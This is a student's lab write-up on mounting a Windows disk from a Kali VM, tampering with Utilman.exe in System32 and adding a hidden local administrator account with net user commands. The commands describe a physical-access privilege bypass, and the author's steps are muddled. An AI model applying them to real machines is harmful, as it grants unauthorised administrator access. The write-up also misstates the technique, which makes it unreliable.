This lab was pretty simple thanks to the instructions for setting up my personalized VMware. It is cool I can change the bios to make it boot my kali box. Once I booted my kali box, I opened terminal and used the command fdisk -l to figure out my windows machine. 

For Mounting disk, i did the command:

mkdir windows_mount

mount -t ntfs /dev/sda2 windows_mount      (Make sure in root user because you need permissions to do this command

Then I went to the directory to system32 where all the operating system files are stored. I did this by typing:

cd windows_mount/Windows/System32

Then I moved Utilman.exe to another name I did this by:

mv Utilman.exe kappa.exe

then to copy cmd.exe as my kappa.exe:

cp cmd.exe kappa.exe

I then shut down my VM and opened my Windows VM.

I went to my file explorer and looked for C:\Windows\system32\kappa.exe (Run as Admin)

Then I did net user kali /add - to add a new user called kali in cmd without logging into it.

then net localgroup administrators Kali /add

Once that was done, Kali showed up when I restarted my windows box as another user on the bottom left corner of the windows screen.

Thanks!